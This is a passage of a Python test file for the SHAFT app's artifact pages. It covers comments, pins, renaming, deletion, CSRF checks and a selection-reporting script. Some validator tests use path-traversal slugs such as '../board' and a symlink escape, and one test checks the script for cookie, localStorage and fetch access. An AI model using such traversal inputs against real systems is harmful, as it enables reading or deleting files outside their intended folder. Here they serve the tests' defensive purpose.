        result = subprocess.run([NODE], input=script, text=True, capture_output=True, check=False, timeout=5)
        self.assertEqual(result.returncode, 0, result.stderr)

    @requires_node
    def test_popout_uses_per_instance_windows_and_leaves_blocked_clicks_to_the_link(self):
        """2026-12-10: the gate failed to start this browser test on a Mac without Node."""
        js = Path(web.__file__).parent / "web_static" / "web.js"
        script = r"""
const fs = require("node:fs"), vm = require("node:vm"), assert = require("node:assert/strict");
const handlers = [];
const document = {
  readyState: "loading",
  addEventListener(type, fn) { if (type === "click") handlers.push(fn); },
  querySelector: () => null, querySelectorAll: () => [], getElementById: () => null,
};
const location = { href: "https://shaft.test/i/a/chat" };
let open;
const window = { addEventListener() {}, open(...args) { return open(...args); } };
vm.runInNewContext(fs.readFileSync(process.argv[1], "utf8"), { document, window, location, URL, setInterval() {} });
async function click(href, popout = "", blocked = false) {
  const link = { href, dataset: { popout } };
  const calls = [];
  let prevented = false, focused = false;
  open = (...args) => {
    calls.push(args);
    return blocked ? null : { focus() { focused = true; } };
  };
  const target = { closest: selector => selector === "[data-popout]" ? link : null };
  for (const fn of handlers) await fn({ target, preventDefault() { prevented = true; } });
  return { calls, prevented, focused };
}
(async () => {
  for (const [path, popout, name] of [
    ["/i/a/artifacts?a=board", "", "shaft-artifact-a/board"],
    ["/i/b/artifacts?a=board", "", "shaft-artifact-b/board"],
    ["/i/a/doc?path=sub%2Fa%20b.md", "shaft-doc-a/sub/a b.md", "shaft-doc-a/sub/a b.md"],
  ]) {
    const href = "https://shaft.test" + path;
    for (const blocked of [false, true]) {
      assert.deepEqual(await click(href, popout, blocked), {
        calls: [[href, name, "popup,width=1000,height=760"]], prevented: !blocked, focused: !blocked,
      });
    }
  }
})().catch(err => { console.error(err); process.exitCode = 1; });
"""
        result = subprocess.run([NODE, "-e", script, str(js)], text=True, capture_output=True, timeout=5)
        self.assertEqual(result.returncode, 0, result.stderr)

    def test_a_deck_has_no_second_whole_artifact_comment_button(self):
        # The deck bar comments on the current slide; a duplicate Comment under the deck was the bug.
        d = self.inst / "wisp" / "notes" / "artifacts" / "show"
        (d / "slides").mkdir(parents=True)
        (d / "deck.json").write_text(json.dumps({"v": 1, "title": "Show", "size": "16:9", "order": ["one"]}))
        (d / "slides" / "one.html").write_text('<section id="one"><h2>One</h2></section>')
        deck = self.req("/fragment/docs/wisp?art=show", cookie=self.cookie).body
        self.assertIn(b"data-art-comment", deck)
        self.assertNotIn(b"Comment on the whole artifact", deck)
        board = self.req("/fragment/docs/wisp?art=board", cookie=self.cookie).body
        self.assertIn(b"Comment on the whole artifact", board)

    def test_the_web_comment_form_target_round_trips_without_an_anchor(self):
        r = self.req("/fragment/docs/wisp?art=board", cookie=self.cookie)
        target = re.search(rb'data-art-comment data-doc="([^"]+)" data-sha="([^"]+)"', r.body)
        self.assertIsNotNone(target, r.body)
        doc, sha = (value.decode() for value in target.groups())
        self.assertEqual(doc, "notes/artifacts/board/")
        self.assertIn(b'aria-label="Comment on the whole artifact"', r.body)
        form = {"pid": "p-" + "9" * 16, "doc": doc, "sha": sha, "text": "Show the units"}
        posted = self.req("/docs/wisp/comment", "POST", cookie=self.cookie, body=urlencode(form).encode(),
                          headers={"sec-fetch-site": "same-origin", "x-csrf-token": self.csrf(self.cookie),
                                   "content-type": "application/x-www-form-urlencoded"})
        self.assertEqual(posted.status, 200, posted.body)
        self.assertIn(b"notes/artifact-comments/", posted.body)
        [thread] = self.get("/app/v1/artifacts/wisp/page?slug=board")["threads"]
        self.assertIsNone(thread["anchor"])
        self.assertEqual(thread["posts"][0]["text"], "Show the units")
        drawer = self.req(f"/fragment/docs/wisp?art=board&thread={thread['id']}", cookie=self.cookie).body
        for label in (b"the whole artifact", b"Show the units", b"Reply", b"Resolve", b"Next cycle"):
            self.assertIn(label, drawer)

    def test_the_app_lists_and_fetches_it_as_json_never_as_a_page(self):
        listing = self.get("/app/v1/artifacts/wisp")
        self.assertEqual([a["slug"] for a in listing["artifacts"]], ["board"])
        page = self.get("/app/v1/artifacts/wisp/page?slug=board")
        self.assertIn('<meta http-equiv="Content-Security-Policy"', page["html"])
        self.assertEqual(page["version"], listing["artifacts"][0]["version"])
        self.assertEqual(self.api("/app/v1/artifacts/wisp/page?slug=nope").status, 404)
        self.assertEqual(self.api("/app/v1/artifacts/wisp/page?slug=../x").status, 409)
        self.assertEqual(self.api("/app/v1/artifacts/wisp/page").status, 400)
        self.assertEqual(self.api("/app/v1/artifacts/wisp", bearer=False).status, 401)

    # -- pinned to the sidebar (operator, 2026-11-30: pin each artifact on its own, on web, iPhone/iPad and Mac) -------
    def pin(self, slug="board", pinned=True, **extra):
        return self.api("/app/v1/artifacts/wisp/pin", "POST", {"slug": slug, "pinned": pinned, **extra})

    def put(self, slug, title):
        d = self.inst / "wisp" / "notes" / "artifacts" / slug
        d.mkdir(parents=True, exist_ok=True)
        (d / "index.html").write_text(f"<title>{title}</title>")
        return d

    def test_operator_deletes_a_page_and_closes_its_open_comments(self):
        self.assertIs(self.get("/app/v1/artifacts/wisp")["can_delete"], True)
        self.assertEqual(self.comment().status, 200)
        self.assertIn("notes/artifacts/board/", doc_comments.waiting("wisp"))
        path = "/app/v1/artifacts/wisp/delete"
        self.error(self.api(path, "POST", {"slug": "board"}, bearer=False), 401, "unpaired")
        for invalid in ("../board", "board\n", [], ""):
            self.error(self.api(path, "POST", {"slug": invalid}), 400, "bad_request")
        self.assertEqual(self.get(path, method="POST", data={"slug": "board"}),
                         {"said": "Board deleted.", "pins": [], "sidebar_pins": []})
        self.error(self.api(path, "POST", {"slug": "board"}), 404, "not_found")
        self.assertEqual(self.get("/app/v1/artifacts/wisp")["artifacts"], [])
        target = "notes/artifacts/board/"
        self.assertEqual([t["state"] for t in doc_comments.threads("wisp", target)], ["resolved"])
        self.assertEqual(doc_comments.open_counts("wisp"), {})
        self.assertEqual(doc_comments.waiting("wisp"), "")
        self.assertEqual(doc_comments.take_notices("wisp"), [])
        late = {"pid": "p-" + "9" * 16, "doc": target, "sha": "old", "text": "Too late", "send": ""}
        self.error(self.api("/app/v1/docs/wisp/comment", "POST", late), 409, "refused")     # still open elsewhere
        self.assertEqual((self.inst / "wisp/notes/artifact-comments/board.md").read_text(),
                         "# Comments on notes/artifacts/board/\n")
        self.assertNotIn(("wisp", "board"), artifacts._cache)

    def test_delete_refuses_links_and_leaves_the_target_untouched(self):
        board = self.inst / "wisp/notes/artifacts/board"
        (board.parent / "linked").symlink_to(board, target_is_directory=True)
        self.error(self.api("/app/v1/artifacts/wisp/delete", "POST", {"slug": "linked"}), 409, "refused")
        self.assertTrue((board.parent / "linked").is_symlink())
        self.assertIn("Board", (board / "index.html").read_text())

    def test_delete_still_succeeds_when_a_problem_page_cannot_be_cleaned_up(self):
        page = self.put("big", "x" * artifacts.MAX_PAGE)
        self.assertTrue(artifacts.summary("wisp", "big")["problems"])
        with mock.patch.object(artifacts.shutil, "rmtree", side_effect=OSError("cleanup failed")):
            self.assertEqual(artifacts.delete("wisp", "big"), {"slug": "big", "title": "big"})
        self.assertFalse(page.exists())
        [hidden] = page.parent.glob(".deleted-*")
        self.assertTrue((hidden / "index.html").is_file())
        self.assertEqual([a["slug"] for a in artifacts.listing("wisp")], ["board"])
        self.assertIn("cleanup failed", (self.sup / "supervisor.log").read_text())

    def test_delete_rename_failure_refuses_and_leaves_no_notice(self):
        with mock.patch.object(artifacts.os, "rename", side_effect=PermissionError("rename denied")):
            with self.assertRaisesRegex(artifacts.Refused, "rename denied"):
                artifacts.delete("wisp", "board")
        self.assertEqual(artifacts.summary("wisp", "board")["title"], "Board")
        self.assertEqual(deck_history.take_notices("wisp"), ([], {}))

    def test_delete_succeeds_when_its_follow_up_operations_fail(self):
        with (mock.patch.object(deck_history, "deleted", side_effect=OSError("notice failed")),
              mock.patch.object(order, "set_pin", side_effect=OSError("unpin failed")),
              mock.patch.object(doc_comments, "close_threads", side_effect=OSError("comments failed"))):
            self.assertEqual(artifacts.delete("wisp", "board"), {"slug": "board", "title": "Board"})
        self.assertEqual(artifacts.listing("wisp"), [])
        log = (self.sup / "supervisor.log").read_text()
        for error in ("notice failed", "unpin failed", "comments failed"):
            self.assertIn(error, log)

    def test_web_delete_is_available_on_the_tab_and_open_chat_but_not_archived(self):
        archived = self.chat([], state="ended")
        for url in ("/i/wisp/artifacts?a=board", "/fragment/docs/wisp?art=board"):
            body = self.req(url, cookie=self.cookie).body
            self.assertIn(b'data-post="/artifacts/wisp/delete" data-after="artifact-deleted"', body)
            self.assertIn(b'aria-label="Delete the artifact"', body)
            self.assertIn(b'Delete Board? It leaves every device and its open comments are closed. '
                          b'wisp hears of it with your next message or at its next cycle.', body)
        body = self.req(f"/fragment/docs/wisp?art=board&id={archived['id']}", cookie=self.cookie).body
        self.assertIn(b"Open in the current chat to comment", body)
        self.assertNotIn(b'/artifacts/wisp/delete', body)
        self.assertNotIn(b'/artifacts/wisp/delete', self.req("/i/wisp/artifacts?a=gone", cookie=self.cookie).body)

    # -- renamed by the operator (2026-12-17: from the sidebar and from the artifact itself) ------------------------------
    def rename(self, title, slug="board"):
        return self.api("/app/v1/artifacts/wisp/rename", "POST", {"slug": slug, "title": title})

    def test_operator_renames_a_page_everywhere_and_the_name_outlives_a_rewrite(self):
        self.assertIs(self.get("/app/v1/artifacts/wisp")["can_rename"], True)
        self.assertEqual(self.pin().status, 200)
        version = self.get("/app/v1/artifacts/wisp")["artifacts"][0]["version"]
        r = self.rename("  Q4   board ")
        self.assertEqual(r.status, 200, r.body)
        answer = json.loads(r.body)
        self.assertEqual((answer["said"], answer["slug"], answer["title"]), ("Renamed to Q4 board.", "board", "Q4 board"))
        self.assertEqual([p["title"] for p in answer["sidebar_pins"]], ["Q4 board"])
        [row] = self.get("/app/v1/artifacts/wisp")["artifacts"]
        self.assertEqual((row["title"], row["version"]), ("Q4 board", version))    # a name is not an edit of the page
        self.assertEqual(self.get("/app/v1/artifacts/wisp/page?slug=board")["title"], "Q4 board")
        self.assertEqual(self.get("/app/v1/instances")["sidebar_pins"][0]["title"], "Q4 board")
        self.assertEqual(artifacts._cache[("wisp", "board")][1]["title"], "Board")   # the cached summary is untouched
        # the instance writes its page again with its own <title>: the operator's name still shows
        self.put("board", "Board, rewritten")
        self.assertEqual(self.get("/app/v1/artifacts/wisp")["artifacts"][0]["title"], "Q4 board")
        # the instance hears of it once
        notices, _ = deck_history.take_notices("wisp")
        self.assertEqual(notices, ["[The operator renamed the artifact notes/artifacts/board/: \"Board\" → \"Q4 board\". Every "
                                   "device shows it by that name now, whatever title its files carry; call it that.]"])
        self.assertEqual(deck_history.take_notices("wisp"), ([], {}))
        # an empty title gives back the page's own
        self.assertEqual(json.loads(self.rename("").body)["title"], "Board, rewritten")
        self.assertEqual(self.get("/app/v1/artifacts/wisp")["artifacts"][0]["title"], "Board, rewritten")
        self.assertEqual(display_names.names(), {})

    def test_artifact_and_document_names_share_the_store_and_cycle_notices(self):
        from supervisor import docs
        root = self.inst / "wisp"
        (root / "notes/docs/board.md").write_text("Board document")
        self.assertEqual(self.rename("Renamed board").status, 200)
        docs.rename("wisp", "board.md", "Renamed document")
        self.assertEqual(display_names.names(),
                         {"wisp/board": "Renamed board", "wisp/doc:board.md": "Renamed document"})
        deck_history.deliver_cycle("wisp", root)
        [notice] = (root / "inbox").glob("*-from-supervisor-decks.md")
        text = notice.read_text()
        self.assertIn('renamed the artifact notes/artifacts/board/: "Board" → "Renamed board"', text)
        self.assertIn('renamed the document notes/docs/board.md: "board.md" → "Renamed document"', text)
        self.assertEqual(deck_history.take_notices("wisp"), ([], {}))

    def test_rename_refuses_bad_titles_and_missing_artifacts(self):
        path = "/app/v1/artifacts/wisp/rename"
        self.error(self.api(path, "POST", {"slug": "board", "title": "x"}, bearer=False), 401, "unpaired")
        for title in ("two\nlines", "bell\x07", "x" * (artifacts.TITLE_MAX + 1), 3, None):
            with self.subTest(title=title):
                self.error(self.rename(title), 400, "bad_request")
        for slug in ("../board", "", []):
            self.error(self.api(path, "POST", {"slug": slug, "title": "x"}), 400, "bad_request")
        self.error(self.rename("Ghost", slug="nope"), 404, "not_found")
        self.assertEqual(self.get("/app/v1/artifacts/wisp")["artifacts"][0]["title"], "Board")
        self.assertEqual(deck_history.take_notices("wisp"), ([], {}))

    def test_renaming_back_and_forth_leaves_no_notice_and_delete_forgets_the_name(self):
        self.assertEqual(self.rename("Other").status, 200)
        self.assertEqual(self.rename("Board").status, 200)         # its own title: nothing stored, nothing to tell
        self.assertEqual(display_names.names(), {})
        self.assertEqual(deck_history.take_notices("wisp")[0], [])
        self.assertEqual(self.rename("Kept").status, 200)
        artifacts.delete("wisp", "board")
        self.assertEqual(display_names.names(), {})
        self.put("board", "Board again")                          # one made again later starts with its own title
        self.assertEqual(self.get("/app/v1/artifacts/wisp")["artifacts"][0]["title"], "Board again")
        notices, _ = deck_history.take_notices("wisp")
        self.assertEqual(len(notices), 1)
        self.assertIn("The operator deleted the artifact", notices[0])

    def test_a_renamed_deck_shows_the_name_until_a_title_is_typed_in_its_editor(self):
        d = self.inst / "wisp/notes/artifacts/show"
        (d / "slides").mkdir(parents=True)
        (d / "deck.json").write_text(json.dumps({"v": 1, "title": "Show", "size": "16:9", "order": ["one"]}))
        (d / "slides" / "one.html").write_text('<section id="one"><h2>One</h2></section>')
        self.assertEqual(self.rename("Pitch", slug="show").status, 200)
        self.assertEqual(artifacts.summary("wisp", "show")["title"], "Pitch")
        state = self.get("/app/v1/artifacts/wisp/deck?slug=show")
        self.assertEqual(state["title"], "Pitch")
        self.assertEqual(self.get("/app/v1/artifacts/wisp/page?slug=show")["title"], "Pitch")
        edited = self.get("/app/v1/artifacts/wisp/deck", method="POST",
                          data={"slug": "show", "base": {"deck": state["sha"]}, "title": "Typed"})
        self.assertEqual(edited["title"], "Typed")
        self.assertEqual(artifacts.summary("wisp", "show")["title"], "Typed")
        self.assertEqual(display_names.names(), {})

    def test_web_delete_requires_pairing_and_csrf_and_moves_to_the_remaining_artifact(self):
        self.put("other", "Other")
        self.assertEqual(self.pin().status, 200)
        path, body = "/artifacts/wisp/delete", b"slug=board"
        headers = {"sec-fetch-site": "same-origin", "x-csrf-token": self.csrf(self.cookie),
                   "content-type": "application/x-www-form-urlencoded"}
        self.assertEqual(self.req(path, "POST", headers=headers, body=body).status, 403)
        self.assertEqual(self.req(path, "POST", cookie=self.cookie, body=body).status, 403)
        result = self.req(path, "POST", cookie=self.cookie, body=body, headers=headers)
        self.assertEqual(result.status, 200, result.body)
        self.assertIn(b"Board deleted.", result.body)
        for url in ("/i/wisp/artifacts", "/fragment/docs/wisp?art=-"):
            next_artifact = self.req(url, cookie=self.cookie).body
            self.assertIn(b'selected aria-current="page">Other</option>', next_artifact)
            self.assertNotIn(b"not there any more", next_artifact)
        self.assertNotIn(b'class="railpins"', self.req("/fragment/rail", cookie=self.cookie).body)
        self.assertEqual(self.req(path, "POST", cookie=self.cookie, body=body, headers=headers).status, 404)

    def test_an_artifact_pinned_on_one_device_is_in_every_sidebar_the_last_pinned_first(self):
        self.put("costs", "Costs")
        self.assertEqual(self.get("/app/v1/instances")["pins"], [])
        self.assertEqual([a["pinned"] for a in self.get("/app/v1/artifacts/wisp")["artifacts"]], [False, False])
        before = self.api("/app/v1/instances").headers["ETag"]
        r = self.pin("board")
        self.assertEqual(r.status, 200, r.body)
        board = {"instance": "wisp", "slug": "board", "title": "Board",
                 "version": artifacts.summary("wisp", "board")["version"]}
        self.assertEqual(json.loads(r.body)["pins"], [board])
        # the list the apps poll changes with it (a new ETag): another device's sidebar shows it at its next poll
        self.assertNotEqual(self.api("/app/v1/instances", headers={"if-none-match": before}).status, 304)
        self.assertEqual(self.pin("costs").status, 200)
        self.assertEqual([p["slug"] for p in self.get("/app/v1/instances")["pins"]], ["costs", "board"])
        self.assertEqual({a["slug"]: a["pinned"] for a in self.get("/app/v1/artifacts/wisp")["artifacts"]},
                         {"board": True, "costs": True})
        # pinning again is idempotent and keeps its place; unpinning one leaves the other
        self.assertEqual([p["slug"] for p in json.loads(self.pin("board").body)["pins"]], ["costs", "board"])
        self.assertEqual(json.loads(self.pin("costs", False).body)["pins"], [board])
        self.assertEqual(json.loads(self.pin("costs", False).body)["pins"], [board])
        self.assertEqual(json.loads((self.sup / "web" / "artifact-pins.json").read_text())["ids"], ["wisp/board"])

    def test_a_pin_needs_a_real_artifact_and_a_boolean(self):
        self.assertEqual(self.pin("nope").status, 404)
        self.assertEqual(self.pin("../x").status, 400)
        self.assertEqual(self.pin("board", "yes").status, 400)
        self.assertEqual(self.api("/app/v1/artifacts/wisp/pin", "POST", {}).status, 400)
        self.assertEqual(self.api("/app/v1/artifacts/ghost/pin", "POST", {"slug": "board"}).status, 404)
        self.assertEqual(self.api("/app/v1/artifacts/wisp/pin", "POST", {"slug": "board"}, bearer=False).status, 401)
        self.assertEqual(self.pin("nope", False).status, 200)       # unpinning what is not pinned changes nothing
        self.assertEqual(self.get("/app/v1/instances")["pins"], [])

    def test_a_pin_whose_artifact_is_gone_is_left_out_until_it_comes_back_and_a_paused_instance_hides_its_pins(self):
        self.assertEqual(self.pin("board").status, 200)
        d = self.inst / "wisp" / "notes" / "artifacts" / "board"
        shutil.rmtree(d)
        artifacts._cache.clear()
        self.assertEqual(self.get("/app/v1/instances")["pins"], [])
        self.put("board", "Board again")
        self.assertEqual([p["title"] for p in self.get("/app/v1/instances")["pins"]], ["Board again"])
        (self.sup / "paused-wisp").write_text("")
        self.assertEqual(self.get("/app/v1/instances")["pins"], [])
        self.assertNotIn("Board again", self.req("/fragment/rail", cookie=self.cookie).body.decode())

    def test_a_pinned_artifact_past_the_listed_hundred_is_still_listed(self):
        """Review 2026-11-30: the listing reads the 100 last changed folders, so an older pinned artifact opened from
        its sidebar row as "not there any more" on the web and in the apps."""
        self.assertEqual(self.pin("board").status, 200)
        newer = artifacts.MAX_ARTIFACTS
        root = self.inst / "wisp" / "notes" / "artifacts"
        old = (root / "board").stat().st_mtime
        for i in range(newer):
            d = self.put(f"n{i:03}", f"N{i}")
            os.utime(d, (old + 10 + i, old + 10 + i))
        slugs = [a["slug"] for a in self.get("/app/v1/artifacts/wisp")["artifacts"]]
        self.assertEqual(len(slugs), newer + 1)
        self.assertIn("board", slugs)
        frame = self.req("/fragment/artifacts/wisp?a=board&part=frame", cookie=self.cookie).body.decode()
        self.assertNotIn("data-art-missing", frame)
        self.assertEqual(self.pin("board", False).status, 200)        # unpinned, it is past the hundred again
        self.assertNotIn("board", [a["slug"] for a in self.get("/app/v1/artifacts/wisp")["artifacts"]])

    def test_a_pin_of_the_instance_on_screen_keeps_its_thread_open(self):
        """Review 2026-11-30: the rail's pin link opened Main over the thread on screen; the apps keep that thread."""
        from supervisor import web_chat
        self.assertEqual(self.pin("board").status, 200)
        chat = web_chat.new_thread("wisp", "operator")
        rail = self.req(f"/fragment/rail?c=i:wisp&t={chat['id']}", cookie=self.cookie).body.decode()
        self.assertIn(f'href="/i/wisp/chat?id={chat["id"]}&amp;art=board" class="pin"', rail)
        elsewhere = self.req("/fragment/rail?c=i:wisp&t=from", cookie=self.cookie).body.decode()
        self.assertIn('href="/i/wisp/chat?art=board" class="pin"', elsewhere)
        page = self.req(f"/i/wisp/chat?id={chat['id']}&art=board", cookie=self.cookie)
        self.assertEqual(page.status, 200, page.body)
        self.assertIn(f'data-poll="/fragment/docs/wisp?art=board&amp;id={chat["id"]}"'.encode(), page.body)

    def test_the_web_rail_lists_pins_above_the_chats_and_the_picker_pins_and_unpins(self):
        page = self.req("/fragment/docs/wisp?art=board", cookie=self.cookie).body.decode()
        self.assertIn('data-post="/artifacts/wisp/pin"', page)
        self.assertIn('name="pinned" value="1"', page)
        self.assertNotIn('class="railpins"', self.req("/fragment/rail", cookie=self.cookie).body.decode())
        headers = {"sec-fetch-site": "same-origin", "x-csrf-token": self.csrf(self.cookie),
                   "content-type": "application/x-www-form-urlencoded"}
        # without the page's CSRF token, nothing
        self.assertEqual(self.req("/artifacts/wisp/pin", "POST", cookie=self.cookie, body=b"slug=board",
                                  headers={"content-type": "application/x-www-form-urlencoded"}).status, 403)
        r = self.req("/artifacts/wisp/pin", "POST", cookie=self.cookie, body=b"slug=board&pinned=1", headers=headers)
        self.assertEqual(r.status, 200, r.body)
        self.assertIn(b"Pinned to the sidebar", r.body)
        rail = self.req("/fragment/rail", cookie=self.cookie).body.decode()
        self.assertIn('class="railpins"', rail)
        self.assertLess(rail.index('class="railpins"'), rail.index(">Chats<"))
        self.assertIn('href="/i/wisp/chat?art=board" class="pin" data-pin="wisp/board"', rail)
        self.assertIn('<span class="ttl">Board</span><span class="pinof">wisp</span>', rail)
        self.assertIn('aria-label="Unpin Board"', rail)
        for path in ("/fragment/docs/wisp?art=board", "/i/wisp/artifacts?a=board"):
            shown = self.req(path, cookie=self.cookie).body.decode()
            self.assertIn('name="pinned" value="0"', shown)
            self.assertIn('aria-pressed="true"', shown[shown.index('class="act artpin"'):])
        self.assertEqual(self.get("/app/v1/instances")["pins"][0]["slug"], "board")      # the apps see the same pin
        self.assertEqual(self.req("/artifacts/wisp/pin", "POST", cookie=self.cookie, body=b"slug=nope",
                                  headers=headers).status, 404)
        r = self.req("/artifacts/wisp/pin", "POST", cookie=self.cookie, body=b"slug=board&pinned=0", headers=headers)
        self.assertEqual(r.status, 200, r.body)
        self.assertNotIn('class="railpins"', self.req("/fragment/rail", cookie=self.cookie).body.decode())

    # -- comments on an artifact (operator, 2026-11-29: "commentare su un artifact come su un documento") ------------
    def comment(self, text="Make the bars blue", **extra):
        return self.api("/app/v1/docs/wisp/comment", "POST", {"pid": "p-" + "a" * 16, "doc": "notes/artifacts/board/",
                                                               "sha": artifacts.summary("wisp", "board")["version"],
                                                               "text": text, "send": "", **extra})

    def test_a_comment_on_an_artifact_is_kept_listed_and_copied_for_the_instance(self):
        r = self.comment()
        self.assertEqual(r.status, 200, r.body)
        page = self.get("/app/v1/artifacts/wisp/page?slug=board")
        self.assertEqual(page["target"], "notes/artifacts/board/")
        [thread] = page["threads"]
        self.assertEqual((thread["doc"], thread["anchor"], thread["doc_changed"]), ("notes/artifacts/board/", None, False))
        self.assertEqual(thread["posts"][0]["text"], "Make the bars blue")
        self.assertEqual(self.get("/app/v1/artifacts/wisp")["artifacts"][0]["open_comments"], 1)
        from supervisor import web_chat
        web_chat._sync_copies.assert_called_with("wisp", ["notes/artifacts/board/"])   # the CLI writes the copy
        from supervisor import docs
        with mock.patch("builtins.print"):
            self.assertEqual(docs.command("wisp", "comments", "notes/artifacts/board/", None, None, sync=True), 0)
        copy = (self.inst / "wisp" / "notes" / "artifact-comments" / "board.md").read_text()
        self.assertIn("# Comments on notes/artifacts/board/", copy)
        self.assertIn("On the whole artifact.", copy)
        self.assertIn("Make the bars blue", copy)
        # a new version of the page: the thread says the artifact changed since
        (self.inst / "wisp" / "notes" / "artifacts" / "board" / "data.json").write_text('{"n": 8}')
        self.assertTrue(self.get("/app/v1/artifacts/wisp/page?slug=board")["threads"][0]["doc_changed"])

    def test_an_artifact_comment_is_on_the_whole_artifact_and_names_it_to_the_instance(self):
        from supervisor import doc_comments
        self.assertEqual(self.comment().status, 200)
        tid = doc_comments.threads("wisp", "notes/artifacts/board/")[0]["id"]
        said = doc_comments.block("wisp", tid, "p-" + "a" * 16)
        self.assertIn(f"commented on notes/artifacts/board/ ({tid}), on the whole artifact", said)
        self.assertIn(f'"### {tid}"', said)
        self.assertIn("notes/artifacts/board/", doc_comments.waiting("wisp"))
        self.assertIn("notes/artifact-comments/board.md", doc_comments.waiting("wisp"))
        # an instance's answer under ### cN lands in the thread, as for a document
        result = doc_comments.parse_answer("wisp", f"### {tid}\nDone: the bars are blue now.", [tid], tid, "web-x#3")
        self.assertEqual(result["answered"], [{"id": tid, "doc": "notes/artifacts/board/"}])
        self.assertEqual(doc_comments.threads("wisp", "notes/artifacts/board/")[0]["posts"][-1]["by"], "wisp")

    def test_a_comment_on_text_the_page_showed_is_anchored_and_named_so(self):
        """Operator, 2026-11-29: "Devi trovare un modo per commentare la selezione" — the page's selection, reported by
        the supervisor's script (SELECTION_JS), anchors the comment as a document's selection does."""
        from supervisor import doc_comments
        r = self.api("/app/v1/docs/wisp/comment", "POST", {
            "pid": "p-" + "b" * 16, "doc": "notes/artifacts/board/", "sha": "x", "text": "Is this right?", "send": "",
            "anchor": {"exact": "n=7", "prefix": "Total ", "suffix": " items", "start": 0}})
        self.assertEqual(r.status, 200, r.body)
        [thread] = self.get("/app/v1/artifacts/wisp/page?slug=board")["threads"]
        self.assertEqual(thread["anchor"]["exact"], "n=7")
        said = doc_comments.block("wisp", thread["id"], "p-" + "b" * 16)
        self.assertIn(f'commented on notes/artifacts/board/ ({thread["id"]}), on the text "n=7"', said)
        self.assertIn('between "Total " and " items"', said)
        self.assertNotIn("raw file", said)                  # never read as a document's raw Markdown

    def test_every_page_reports_its_selection_and_nothing_else(self):
        page = artifacts.page("wisp", "board")["html"]
        self.assertIn(artifacts.SELECTION_JS, page)
        head = page[:page.index(artifacts.SELECTION_JS)]
        self.assertIn('http-equiv="Content-Security-Policy"', head)       # under the page's policy, like its code
        for sent in ("postMessage(m,'*')", "messageHandlers.shaftSelection"):
            self.assertIn(sent, artifacts.SELECTION_JS)
        for never in ("addEventListener('message'", "fetch(", "XMLHttpRequest", "cookie", "localStorage"):
            self.assertNotIn(never, artifacts.SELECTION_JS)              # it only sends, and only the selection

    def test_the_selection_report_says_where_it_ends_and_again_after_a_scroll(self):
        """Operator, 2026-12-15: a small Comment button by the selected text. The apps draw it under the selection's end,
        so the report carries that rectangle (rect) and is sent again when a scroll or a zoom moves it."""
        js = artifacts.SELECTION_JS
        self.assertIn("m.rect=end(r)", js)
        self.assertIn("getClientRects()", js)                            # the last line of the selection, not its box
        self.assertIn("visualViewport", js)                              # a pinch-zoomed page on iPhone and iPad
        for moved in ("addEventListener('scroll',moved", "addEventListener('resize',moved)"):
            self.assertIn(moved, js)

    def test_the_apps_demo_page_carries_the_same_selection_script(self):
        """The demo's artifact (DemoServer.swift) is not assembled by the supervisor: it carries SELECTION_JS as written
        here, so Comment on selection works in the demo too, and a change here must be copied there."""
        demo = (Path(__file__).resolve().parents[2] / "apps/shaft/Packages/SHAFTKit/Sources/SHAFTKit/Demo/DemoServer.swift")
        self.assertIn(artifacts.SELECTION_JS.replace("\\", "\\\\"), demo.read_text())

    def test_an_artifact_target_is_never_taken_for_a_document(self):
        from supervisor import doc_comments
        self.assertTrue(doc_comments.is_artifact("notes/artifacts/board/"))
        for doc in ("plan.md", "notes/artifacts/board/index.md", "notes/artifacts/../x/", "notes/artifacts/Board/"):
            self.assertFalse(doc_comments.is_artifact(doc), doc)
        self.assertEqual(doc_comments._rel("notes/artifacts/board"), "notes/artifacts/board/")
        self.assertEqual(doc_comments.copy_path("plan.md"), "notes/comments/plan.md")


    def test_the_apps_side_panel_loads_each_artifact_it_is_switched_to(self):
        """Bug 2026-12-08: with an artifact open in the apps' side panel, opening another (a pinned one in the sidebar)
        span forever. The panel replaces its path [A] with [B] and NavigationStack keeps the destination's view, so a
        load that ran once per view never asked for B. Each artifact is its own view (`.id(slug)`) and loads on its slug
        (`.task(id: slug)`); the web view reloads on slug and version. Seen live with DevServer/mac-artifact-switch.drive."""
        apps = Path(__file__).resolve().parents[2] / "apps/shaft/Shared/Artifacts"
        panel = (apps / "ArtifactsPanel.swift").read_text()
        destination = re.search(r"\.navigationDestination\(for: String\.self\) \{ slug in(.*?)\n            \}", panel, re.S)
        self.assertIsNotNone(destination)
        self.assertIn(".id(slug)", destination.group(1))
        self.assertIn(".task(id: slug) { await artifacts.load(slug) }", panel)
        self.assertNotRegex(panel, r"\.task \{ await artifacts\.load\(slug\) \}")
        web = (apps / "ArtifactWebView.swift").read_text()
        update = re.search(r"func update\(_ host: ArtifactWebView, in view: WKWebView\) \{(.*?)"
                           r"\n {8}\}", web, re.S)
        self.assertIsNotNone(update, "ArtifactWebView.Coordinator.update is missing")
        reload = re.search(r'let key = deckEnabled \? page\.slug : "\\\(page\.slug\)\\n\\\(page\.version\)"'
                           r'\s+if loadedPageKey != key \{(.*?)\n {12}\}', update.group(1), re.S)
        self.assertIsNotNone(reload, "Plain artifacts must reload when either slug or version changes")
        self.assertIn("loadedPageKey = key", reload.group(1))
        self.assertIn("view.loadHTMLString(page.html, baseURL: nil)", reload.group(1))
